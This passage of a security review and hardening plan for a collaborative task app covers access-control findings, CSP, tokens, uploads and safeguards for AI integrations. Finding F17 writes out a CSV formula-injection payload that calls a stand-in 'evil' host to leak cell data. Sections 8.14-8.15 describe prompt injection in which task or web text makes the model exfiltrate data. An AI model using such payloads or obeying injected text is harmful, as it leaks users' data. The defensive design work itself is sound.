- Evidence: the role picker writes any row's role when the actor is owner or manager (`TMB:9671-9687`). This contradicts "only the owner takes a manager off a place" (`TM:842-855`).
- Fix: a separate `memberships` table with its own endpoints. Suggested rule (decision D1): only the owner promotes, demotes or removes managers, and nobody changes their own role.

**F14 Medium (new): read-only and presence on collab docs.**
- Evidence: shared notes are view-only in the prototype (`SharedNoteDialog.jsx:55`), but Yjs makes any connected client a potential writer and broadcaster.
- Fix: §6.2 and §6.4.

**F15 Medium: rich-text sanitisation.**
- Evidence: the prototype sanitises on render only (`RichText.jsx:11` → `toRichHtml`). In v2 the content arrives as raw Yjs updates that never pass the editor's input sanitiser.
- What is already good, and should be kept: the allowlist (`richText.js:25-122`), `safeUrl` (http, https and mailto only, no control characters), `rel="noopener noreferrer"`, no style attributes, and mention-uid validation.
- Fix: §6.6, with server-derived HTML sanitised on write and again on render. Keep `sanitize-html` pinned and patched.

**F16 Medium (new): DoS through huge docs and updates.**
- Evidence: library defaults (§6.3). Inline images up to 1 MB each live inside content today (`attachments.js:8, 74-80`).
- Fix: §6.3 and §6.8.

**F17 Low-medium: CSV formula injection.**
- Evidence: `csvCell` quotes only `",\n\r` (`integrations.js:178-181`).
- Failure: a task named `=HYPERLINK("https://evil/?"&A1)` runs in Excel or Sheets.
- Fix: prefix cells starting with `= + - @ \t \r` with `'`. Generate exports on the server, scoped (`integrations.js:63-92`), streamed and audited.

**F18 Low: "Convert to parent task" has no check of its own.**
- Evidence: the `toParent` action calls `setState({parent: undefined})` directly (`TMB:4665-4671`). The menu shows it for any subtask (`SubtaskMenu.jsx:309-333`). The sibling "Convert to subtask" checks `canMoveTask` and the depth limit (`TM:570-596, 2083-2086`). Only the generic task guard (`TM:879-881`) catches it, and only when `enforceAccess` is on.
- Fix: the server's "set parent" operation (null or id) uses the same policy as editing or moving the task, for both the old and new parent.

**F19 Low-medium: inline images.**
- Evidence:
  - Pasted or dropped images become data URLs, re-encoded to ≤1200 px and up to `ATTACHMENT_INLINE_LIMIT` = 1 MB each. The 400 KB figure is only the PNG→JPEG switch point (`attachments.js:8, 44-80`).
  - Attachments ≤1 MB are also stored as data URLs (`attachments.js:18-26`).
  - `safeImageSrc` also allows any `https:` image (`richText.js:14-23`), so a tracking pixel learns who read a comment and when.
- Fix:
  - Upload images to the bucket and reference them by a server URL (`/api/files/:id`), never `data:` in a Y.Doc.
  - Restrict `img src` to our own file route (and `lh3.googleusercontent.com` for avatars), in the sanitiser and in the CSP.
  - Migrate existing data URLs.

**F20 Low: API token handling.**
- Evidence:
  - Good: `newToken` uses 128-bit `getRandomValues` (`integrations.js:46-50`), is shown once, and only `last4` is kept (`integrations.js:369`). Guests are blocked (`integrations.js:360`).
  - Weak: expiry defaults to `"never"` (`integrations.js:357`, `ApiTokensSection.jsx:48`), with options never/30d/90d/1y (`integrations.js:29`). There are no scopes. The limit is 50 per user (`integrations.js:27`).
- Fix: §8.6.

**F21 Low: sprint stats and days off are overshared.**
- Evidence: Sprint overview is owner-only in the UI (`sprints.js:661`), but `doneStats` is in the sprint object everyone reads (`P:266-270`). HRMS days off feed every viewer (`sprints.js:344`).
- Fix: strip `doneStats` for non-owners. Days off per D5.

**F22 Low: demo affordances and the creator list live in client code.**
- Evidence: `APPROVED_CREATORS` (`WS:22`). `AccountSwitcher.jsx`, `DemoControls.jsx` and `src/demo/` exist. Invite and "Copy sign-in link" copy `window.location.origin` (`TMB:7881, 9706`). There is no invite token; access works purely by email.
- Fix: v2 is a fresh codebase, so port none of the demo code. Creators come from an env var or table. Email-only invites are fine with Google sign-in plus `email_verified`.

**F23 Low (new): invalidation metadata.**
- Failure: broadcasting `{type,id}` to a whole workspace leaks the existence and activity rate of hidden projects to guests.
- Fix: §6.5 recipient filtering.

**F24 Low: guests can create and delete tasks in shared projects.**
- Evidence: `canDeleteTask` applies the same rule to every role (`TM:346-353`), and guests can create tasks (`TM:2782`).
- Fix: keep the behaviour (it matches the prototype). Decide D2.

---

## 8. Implementation guidelines

### 8.1 One policy module
- `server/policy.ts` exports pure functions: `canAccessProject`, `taskAccess`, `docAccess`, `canEditSetting`, `canManageTrash`, `canDeleteComment`, `canDeleteProjectNote`, `sprintChangesAllowed`, `notificationRecipients` and `eventRecipients`. They port `P`, `projectNotes.js:61-62`, `sprints.js:830` and the `TM.setState` guards.
- It is the **only** place access is decided. It is used by:
  - route handlers and Server Actions
  - Hocuspocus `onAuthenticate` and the periodic re-check
  - the invalidation fan-out
  - jobs (anything that notifies or emits)
  - the public API
- Writes check **both old and new state** (moves, re-parenting, share changes).
- Test it table-driven: one test per §5 row × persona (owner, manager, member, guest, manager taken off a project, removed user).

### 8.2 Validation (zod at every boundary)
Every boundary has a zod schema with `.strict()`, so unknown fields are rejected. Only the runner's requests differ: their unknown fields are dropped (8.15):
- HTTP bodies and query strings
- route params
- document names
- (Hocuspocus messages are binary Yjs and can't be schema-checked; the document name is, and §6.3 bounds the rest)
- job payloads
- the public API
- import files

Value rules:
- ids use the prototype's 10-char base36 format. They are generated by the client and **validated by the server**: format, uniqueness, and no id that already exists elsewhere. A client id never grants access to a row the server hasn't authorised.
- enums: role, status, priority, sprint status
- dates are `YYYY-MM-DD`
- durations are positive minutes with a per-entry cap
- length caps: task name ≤500, comment HTML ≤50 KB
- slugs follow `WS:177-193`
- URLs use `safeUrl`

Port the pure validators: work schedule, sprint rules, time entry and subtask depth (`TM:922-934`).

### 8.3 Server-owned fields
These are set in the handler, never read from input: authors (`comment.who`, `log.who`), `created_by`, timestamps, trash owner, notifications, activity, roles and status, `project_id` derivation, `doneStats`, and derived doc HTML/text. This matches the prototype's stripping at `TM:811-813`.

### 8.4 Transactions
One DB transaction per user action, covering the row change, the activity entry, notifications and the audit entry. Invalidation events and socket closes run **after commit**. Specific cases:
- Member removal: membership → share reset (`P:342-394`) → delete sessions → revoke tokens → audit. Then close sockets.
- Trash purge: rows, doc states and bucket deletes (the bucket after commit, idempotently).

Jobs take a Postgres advisory lock or use unique keys so a restart never double-runs them.

### 8.5 Audit log
- One append-only table: `{at, workspace_id, actor_id, action, target_type, target_id, ip_hash, details_json}`.
- Record:
  - sign-in, failed sign-in (not invited), sign-out
  - role changes, member add and remove
  - share changes
  - deletion of spaces, folders and projects
  - trash purge and "Delete all"
  - exports and imports
  - token create and revoke
  - owner-only settings changes
  - sprint complete
  - forced WebSocket disconnects
- The prototype has no audit screen, so at launch the owner or an admin reads it with a SQL query, for example `select * from audit_log where workspace_id=$1 order by at desc limit 200`. An owner-only page needs design sign-off.
- Keep it 1 year (D9). `taskActivity` stays as the per-task history feature, generated on the server.

### 8.6 API tokens
- Format: `tsk_` + 128 random bits (keep `newToken`).
- Store `sha256(token)`, `last4`, `user_id`, `workspace_id`, `scopes`, `expires_at`, `last_used_at` and `revoked_at`. Look up by hash.
- Scope: `read` only. The documented API is read-only (`docs/api/sprints.md`).
- Expiry: keep the dialog's options (never/30d/90d/1y, `integrations.js:29`) and enforce `expires_at` on the server. The default stays "never" as in the prototype unless the owner signs off on 90 days (D7).
- Authorise each call as the owner's **current** membership. Guests and inactive users are rejected.
- Revoke on removal or demotion to guest.
- Require a fresh sign-in (≤10 min) before creating a token (`ApiTokensSection.jsx:51, 125`).
- Rate limit per token, plus a per-IP cap on failed lookups. Keep the 50-token limit.

### 8.7 File uploads
- **Bucket and keys:**
  - Private bucket with no public URLs.
  - Uploads stream through the server (no presigned PUTs; architecture.md §9).
  - The DB stores `{key, name, size, mime, owner, task_id|note_id}`.
  - **The client never supplies a URL.**
- **Checks before storing:**
  - Access to the owning task or note.
  - Size: attachments ≤25 MB proposed (owner decision, architecture.md §15), ≤1 MiB for inline images (the prototype limit, `attachments.js:8`) and ≤2 MB for avatars, the logo and team photos.
  - Type: an allowlist checked against magic bytes, not the browser's type.
- **Downloads** go through `GET /api/files/:id`, which checks access every time and streams the object (a 302 to a presigned URL would need the bucket host in `img-src`). Responses send:
  - `Content-Disposition: attachment` (inline only for png, jpeg, gif and webp)
  - `X-Content-Type-Options: nosniff`
  - `Cache-Control: private`
- **Never serve SVG or HTML inline.** Block executables and active content (`.html .svg .js .exe .bat`, macro Office files) or force them to download.
- Avatars, the logo and team photos: re-encode server-side, or accept only the client's 160 px JPEG after checking magic bytes and size.

### 8.8 Security headers and CSP
```
Content-Security-Policy: default-src 'self'; script-src 'self' 'nonce-{n}' 'strict-dynamic';
  style-src 'self' 'unsafe-inline'; img-src 'self' blob: https://lh3.googleusercontent.com;
  connect-src 'self' wss://<app-host>; font-src 'self'; frame-ancestors 'none';
  base-uri 'none'; form-action 'self' https://accounts.google.com; object-src 'none'
Strict-Transport-Security: max-age=31536000; includeSubDomains
X-Content-Type-Options: nosniff
Referrer-Policy: strict-origin-when-cross-origin
Permissions-Policy: camera=(), microphone=(), geolocation=()
Cross-Origin-Opener-Policy: same-origin
```
- **TipTap:** ProseMirror sets inline styles and the app uses `style={}` heavily, so `style-src 'unsafe-inline'` is needed. That is accepted. Scripts stay nonce-based (Next middleware nonce).
- **WebSocket:** `connect-src` must list the exact `wss://` origin. `'self'` covers same-origin `wss:` in current browsers, but listing it is explicit.
- **Images:** no `data:` in `img-src` once images live in the bucket (F19). During migration of old data URLs, allow `data:` temporarily.
- Ship `Content-Security-Policy-Report-Only` first, fix violations, then enforce.

### 8.9 Secrets
- Kept in the host's secret store as env vars: `BETTER_AUTH_SECRET`, the Google client secret, DB URL, bucket keys, and the HRMS key.
- `RUNNER_TOKEN_HASH` holds only hashes of the AI runner's token (§8.15). The token itself is kept on the runner.
- Nothing goes in the repo or the image.
- Separate values per environment.
- Rotate when a developer with access leaves. Rotating `BETTER_AUTH_SECRET` signs everyone out, which is acceptable.

### 8.10 Backups
- Managed Postgres daily backups or point-in-time recovery (PITR), with ≥30 days retention. Y.Doc state is in Postgres, so it is covered.
- Bucket versioning, or a nightly copy.
- The test stack (deploy.md): a nightly dump (kept 30 days) and file copy to a private R2 bucket at another provider, with a token limited to that bucket. The copy only adds, so files deleted in Tasky (Trash purge, a deleted workspace) stay in the backup. The dump isn't encrypted beyond R2's own at-rest encryption.
- One restore drill before launch.
- Trash auto-purge after `TRASH_DAYS` runs as an idempotent job. Today it happens on load, in `DemoStore.js:406`.

### 8.11 Dependency hygiene
- Keep runtime dependencies small: next, react, better-auth, drizzle, pg, zod, yjs, @hocuspocus/server, @tiptap/*, sanitize-html, an S3 client. Each earns its place.
- Pin with a lockfile. Run `npm audit --omit=dev` in CI.
- Use Renovate or Dependabot, and treat patch updates for next, better-auth, hocuspocus, yjs and sanitize-html as priority.
- Watch Next.js and React Server Components advisories. They matter now that there is server code.

### 8.12 Logging without personal data
- Log ids (user, workspace, doc), action, status and timing.
- Never log:
  - doc contents, Yjs updates or awareness payloads
  - comment or note text
  - emails, cookies, tokens, or OAuth codes or ID tokens
- Hash IPs in the audit log.
- Redact the `Authorization` and `Cookie` headers in request logs.
- Error reports must not include request bodies.

### 8.13 Push notifications and the installed app
- **Same rules as the Inbox (F10).** A push is queued only by `notify()`, in the notification's transaction. Access, membership, read state and the session are checked again when it is sent.
- **Tied to the session.** A subscription belongs to the session that turned push on and is deleted with it, so signing out or expiring ends push on that browser. One browser belongs to one person: turning push on takes it over from whoever used it before.
- **SSRF.** The server POSTs to a URL the browser gives it, so only the browsers' own push services are accepted, over https on the default port (`isPushEndpoint`, `server/push.ts`).
- **Contents.** The payload (task name, a clipped comment, a link) is encrypted for the browser (RFC 8291); the push service can't read it. Logs carry counts and status codes, never an endpoint.
- **Keys.** `VAPID_PRIVATE_KEY` is a secret (§8.9). Only the public key reaches the browser.
- **Service worker** (`public/sw.js`). It caches the offline page and the logo only, so no workspace data is stored in the browser (SEC-27). It opens this origin's links only.

### 8.14 AI apps (MCP)
How it works: [mcp.md](mcp.md). The caller is a language model that can be misled by what it reads, so its arguments are treated like any stranger's.
- **Same rules as the browser.** Tools read the person's own snapshot and write through the registered mutations, with their **current** membership on every call. A role change or removal counts from the next call; removal also ends the connections of someone who has no other workspace.
- **Tokens.** OAuth 2.1 with PKCE. Access tokens are signed, last an hour and are bound to `/api/mcp` (RFC 8707): signature, issuer, audience and expiry are checked, then the consent row, so disconnecting works at once. Refresh tokens rotate, are stored hashed and end after 30 days unused; a used one repeats its own answer for 30 seconds (a lost reply), and after that using it ends all of them. Cookies are never accepted on `/api/mcp`, and an access token is accepted nowhere else.
- **Consent.** An app asks on `/oauth/consent` the first time, and again when it wants more. The page can't be framed, names where the answer goes, and says Tasky hasn't checked the app. The person can give view-only access. No Google profile or email is shared.
- **Open registration.** Any app can register (clients need it) and gains nothing by it; it is rate limited, and apps nobody is connected to are deleted after 30 days. Client metadata addresses are fetched with the plugin's SSRF-safe fetcher.
- **Origin.** A browser may call the endpoint only from Tasky, claude.ai, chatgpt.com or the person's own computer (DNS rebinding).
- **Limits.** 120 calls a minute per person and app; 5 MB per request; 400,000 characters per answer.
- **Audit.** Each change writes a row with `via = 'mcp'`, the tool and the app, never the content.
- **Prompt injection** can't be ruled out: text in a task may tell the model to do something. What limits it: the person's own permissions, view-only connections, tools marked read-only or destructive so the app can ask first, Trash and undo for most deletes, and nothing that hands out a token, exports or deletes a workspace.

### 8.15 AI runs
The plan: [ai-workflow-implementation-plan.md](ai-workflow-implementation-plan.md). Who may start and cancel a run is in §5.
- **One switch.** Without a hash in `RUNNER_TOKEN_HASH`, no run is created and the runner's routes answer 404.
- **The runner's own credential.** The routes under `/api/runner/` accept `Authorization: Bearer tskr_…` (32 random bytes) and nothing else: no session cookie and no API token (`requireRunner`, `server/runnerAuth.ts`). The token is accepted nowhere else.
- **Stored as hashes.** Tasky keeps one or two SHA-256 hashes and compares them in constant time. Two let the token change without a gap.
- **Limits.** 600 calls a minute. Bodies are checked by zod schemas (`lib/runner.ts`) that drop unknown fields, unlike other boundaries, so that the runner and Tasky may be one version apart; and reading stops at 256 KiB for a claim and 1 MiB for events, a finish and a report about a change.
- **One run at a time per lease.** A claimed run gets a random token for that run, valid for 60 seconds at a time (`server/runs.ts`). The next claim replaces it. Calls about a run send it as `x-lease-token`; any other value gets 409 and changes nothing.
- **What a run reaches.** While it is running under its lease, its own task as plain text (names, never an email or a person's id) and the files of that task, of its description and of its live comments; a picture in a text only while the description or a live comment still shows it. It saves outputs on that task only, at most 50, under the upload rules for type, name and size (§8.7). Any other file is 404. A cancelled, finished or requeued run reaches nothing (`server/runs.ts`).
- **Open web.** A project's network option "Open web", the default, lets a run reach any public address, so text in a task or on a web page could make Claude send the task's contents to another site. The owner accepts this risk. "Restricted" limits a run to the allowed domains: choose it for confidential client work.
- **Who can speak to Claude.** Anyone who can edit or comment on a task, a guest too, can put text in front of Claude. A guest's comment is marked as one.
- **A guest** who can open the task reads a run's state, result, files and questions, never its usage, instruction, link or error text.
- **What a run did** may quote the task and its files. It is kept for 30 days, read only by members and above of the task's current project, and never sent in a live event. The link to the Claude app is saved only when it is on `https://claude.ai/`.
- **The Claude app.** Whoever has the runner's Claude login can read each run there and write to it. Such a message can't approve or move anything, since no tool does that, and the runner's guard checks every tool call it leads to. Claude Code is also set to read and write only within the task's folder (`runner/src/claude.ts`).
- **What Claude writes** is untrusted. Its summary and questions become a comment through the same sanitiser as a person's (§6.6). Only files the run itself made can be part of its result.
- **Whose rights it uses.** A finished run moves its task on only while the person who started it is a member or above who can open the project. Otherwise a person decides. These changes have no actor, a `run_id`, and an audit row with `via = 'ai'`.
- **Who decides.** The first decision on a request counts; a later one gets 409. Approving a guest's run makes the approver its starter, so a guest's rights never carry a run. An answer or a request for changes takes the lease away from the old runner.
- **What a person writes to Claude** is stored as typed, up to 10,000 characters, and sent to the runner with the next claim. It is never part of a live event, a log line or an audit row.
- **Who is told.** One person gets a notification when a run waits: whoever started it, else the task's manager or assignee, if they may decide, else the owner. It names the stage and holds nothing Claude wrote. It becomes read when the request is decided or cancelled, and the Inbox and push check access again (F10).
- **Secrets on the runner.** The runner removes its token, the values of Claude's login and what looks like a secret from every text it sends, and refuses to save a file that holds one (`runner/src/redact.ts`). It can't see one inside an image, a PDF or a packed archive. It opens a run's files without following links (`runner/src/workspace.ts`).
- **What waits on the runner.** Until Tasky has them, a run's events and result are in a file on the runner, with the run's lease and without the secrets named above (`runner/src/spool.ts`). The folder is 0700 and the files 0600. They are deleted when Tasky has taken the result. A result that nobody asks for goes at the first start of the runner after a week, so on a runner that keeps running it stays longer. A run's file tools can't reach them: they work in its task folder only.
- **Logs.** `tskr_` tokens are redacted like other tokens (§8.12). The claim's answer holds the lease and the project's instructions, so only the run's id is logged, and of an error only its name and code. Event texts, results, answers and the lease are never logged either.

---

## 9. Open decisions for the owner

Until each is decided, the server enforces the prototype's behaviour, **except** where §7 marks a security fix. Those fixes are not optional.

1. **D1 Managers vs managers:** may a manager change or remove another manager, or change their own role? Today: yes (`TMB:9671-9687`).
2. **D2 Guest and manager powers:**
   - Should guests delete tasks or remove attachments?
   - Should managers bulk-purge colleagues' trash ("Delete all")?
   - Are "internal" comments or time hidden from guests needed?
3. **D3 Shared personal notes:**
   - Readable by guests?
   - Should presence be visible between owner and reader? Recommended: no presence for read-only readers, matching the prototype.
   - Should a note tagged with a project be limited to that project's members?
4. **D4 Read-only task descriptions:** is there any role or case that sees a task but must not edit its description? The prototype computes `readOnly` (`TM:2028`), but scoped data never contains such tasks.
5. **D5 HRMS days off and sprint stats:** who sees others' days off? `doneStats` owner-only?
6. **D6 Ownership transfer** and what happens when the owner leaves. *Decided:* the owner can transfer to an active manager or member (Settings → Team and roles) and stays on as a manager; the owner still can't be removed or demoted by anyone else.
7. **D7 API token default expiry:** keep "never" (prototype) or change to 90 days (recommended; changes the dialog default).
8. **D8 Staff domain:** require a Google Workspace `hd` for members and managers? Gmail-only for guests?
9. **D9 Retention and lifetimes:** session length (7 days sliding proposed), audit log (1 year), departed users' data, exports.
10. **D10 Multi-workspace in production:** the prototype supports it (§3). Keep it, or seed one workspace and leave the creator list empty?
11. **D11 Preview environment:** who can reach it? Recommended: behind access control, fake data only.

---

## 10. Acceptance checklist (gate before real data goes in)

- [ ] Policy tests: one table-driven test per §5 row × persona (owner, manager, member, guest, manager taken off, removed user). All pass.
- [ ] No endpoint returns the workspace blob. A guest's responses contain no emails, no other users' personal data, no unshared tasks, comments, notes or logs, no `doneStats`, and no personal-note trash.
- [ ] A role is never defaulted. No membership or an inactive one gives 403 on HTTP and a closed socket on WebSocket.
- [ ] Every mutation has a zod `.strict()` schema and sets server-owned fields itself.
- [ ] Comment edit is author only. Delete is author or manager/owner with access. Time entries are own only, for every role.
- [ ] The Better Auth invite gate is tested:
  - an uninvited Google account gets no user and no session
  - a removed user gets no new session
  - `email_verified=false` is rejected
- [ ] The session cookie is `HttpOnly; Secure; SameSite=Lax` in production (asserted in E2E), and `cookieCache` is off.
- [ ] `trustedOrigins` holds only the production origin.
- [ ] Every mutation route rejects a foreign or missing `Origin`. There are no side effects on GET.
- [ ] The `/api/collab` upgrade rejects a foreign Origin and a missing session (tested with a raw WebSocket client).
- [ ] `onAuthenticate` rejects:
  - a malformed doc name
  - a doc in another workspace
  - another user's personal note
  - an unshared note
  - a trashed doc
  - an inaccessible project's description
- [ ] A read-only connection's update is rejected and not persisted (test).
- [ ] Removal, demotion, unshare/take-off, trash and purge each close the affected sockets within 1 s (test). The periodic re-check closes a socket whose session row was deleted.
- [ ] `maxPayload` (1 MiB) and the doc-size cap (2 MiB) are configured. A test with a 5 MB message shows it rejected and the server responsive. (Rate and per-user caps are optional, §6.3.)
- [ ] Awareness carries no email. Read-only readers get no presence (per D3).
- [ ] Invalidation events are `{type,id}` only and reach only users who can read the item, now or before (test with a guest socket).
- [ ] Derived HTML is generated on the server from the schema and sanitised with the prototype allowlist. A crafted Yjs update with a `javascript:` link or a `<script>` node renders inert everywhere.
- [ ] Mention notifications are created only for active users with project access.
- [ ] Files:
  - private bucket
  - type and size checked on the server
  - download authorised per request
  - `nosniff`
  - no inline SVG or HTML
  - no `data:` images in new content
- [ ] CSV export is server-side, scoped, formula-neutralised and audited.
- [ ] API tokens are hashed, scoped `read`, expiry enforced, re-auth required on creation, and revoked on removal or demotion.
- [ ] The audit log records every §8.5 event and can be read with the documented query.
- [ ] Security headers are deployed (CSP report-only, then enforced), and `connect-src` covers `wss://`.
- [ ] Secrets are only in the host's secret store. Backups are on, and one restore drill is done.
- [ ] `npm audit --omit=dev` is clean in CI, and Renovate or Dependabot is enabled.
- [ ] Logs are checked: no doc content, emails, tokens or cookies.
- [ ] No demo code (account switcher, demo controls, localStorage sessions) exists in the v2 codebase.
